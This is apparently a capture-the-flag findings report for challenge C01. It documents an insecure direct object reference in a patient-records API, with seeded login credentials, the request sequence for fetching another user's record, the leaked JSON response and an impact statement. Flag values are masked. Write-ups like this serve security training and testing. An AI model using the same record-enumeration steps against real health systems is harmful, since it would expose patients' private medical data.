# Findings report — Track 3

> Working copy. Copy each field into the Attack Factory form before 21:30. Flag values are masked here (`HTH{c01_…}`) because this repo is public; the exact literals live in the private form.

## C01 — IDOR on patient records

- **Target:** `https://c01.ctf.attackfactory.com/api/v1/records/1`
- **Vulnerability title:** Insecure direct object reference in the patient-records API
- **Class:** Broken access control / IDOR
- **Self-assessed severity:** high (cross-tenant medical data)
- **Flag:** `HTH{c01_…}`

**Steps to reproduce**

1. Log in with the seeded regular user:
   `POST /api/v1/auth/login` with `{"username":"alice","password":"alice123"}` — response carries alice's JWT (user_id 2).
2. List own records with `GET /api/v1/records` + `Authorization: Bearer <alice token>` — returns only records 2 and 3 (Migraine, Allergies).
3. Request another owner's record: `GET /api/v1/records/1` with the same header.
4. The response is admin's record (owner_id 1, patient `admin`): `{"diagnosis":"Hypertension","id":1,"note":"HTH{c01_…}","owner_id":1,"patient":"admin"}` — the flag sits in the private note.

**Impact**

Any authenticated user can enumerate `/api/v1/records/<id>` and read every other patient's record: diagnosis, patient name, doctor's notes and the flag. The API authorises by "logged in" only, not by record owner, so one low-privilege account exposes the whole clinic dataset.
